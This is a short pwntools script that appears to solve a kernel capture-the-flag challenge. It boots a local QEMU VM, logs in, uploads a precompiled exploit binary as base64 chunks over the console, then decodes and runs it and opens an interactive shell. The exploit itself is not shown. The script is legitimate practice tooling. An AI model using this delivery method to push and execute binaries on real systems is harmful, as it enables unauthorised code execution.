#!/usr/bin/env python3
from pwn import *
import time
import base64

context.log_level = 'info'

# Read the exploit binary
with open("solve_tiny", "rb") as f:
    data = f.read()
b64 = base64.b64encode(data).decode()
print(f"[*] Binary: {len(data)} bytes, b64: {len(b64)}")

p = process(['qemu-system-x86_64',
    '-m', '128M', '-smp', '1', '-cpu', 'qemu64,+smep,+smap',
    '-kernel', 'bzImage', '-initrd', 'initramfs.cpio.gz',
    '-nographic', '-monitor', '/dev/null', '-no-reboot',
    '-append', 'console=ttyS0 quiet kaslr panic=0 oops=panic'
])

print("[*] Booting...")
p.recvuntil(b"buildroot login:", timeout=60)
p.sendline(b"ctf")
time.sleep(2)

print("[*] Uploading exploit...")
p.sendline(b"rm -f /tmp/e.b64")
time.sleep(0.1)

# Upload in chunks
chunk_size = 500
chunks = [b64[i:i+chunk_size] for i in range(0, len(b64), chunk_size)]

for i, chunk in enumerate(chunks):
    cmd = f"echo -n '{chunk}'>>/tmp/e.b64"
    p.sendline(cmd.encode())
    time.sleep(0.02)
    if i % 100 == 0:
        print(f"[*] {i}/{len(chunks)}")
        try: p.recv(timeout=0.1)
        except: pass

time.sleep(1)
print("[*] Decoding...")
p.sendline(b"base64 -d /tmp/e.b64 > /tmp/e && chmod +x /tmp/e")
time.sleep(1)
p.sendline(b"ls -la /tmp/e")
time.sleep(0.5)

print("[*] Running exploit...")
p.sendline(b"/tmp/e")

# Wait for output
time.sleep(5)
try:
    out = p.recv(timeout=30)
    print(out.decode(errors='ignore'))
except:
    pass

p.interactive()
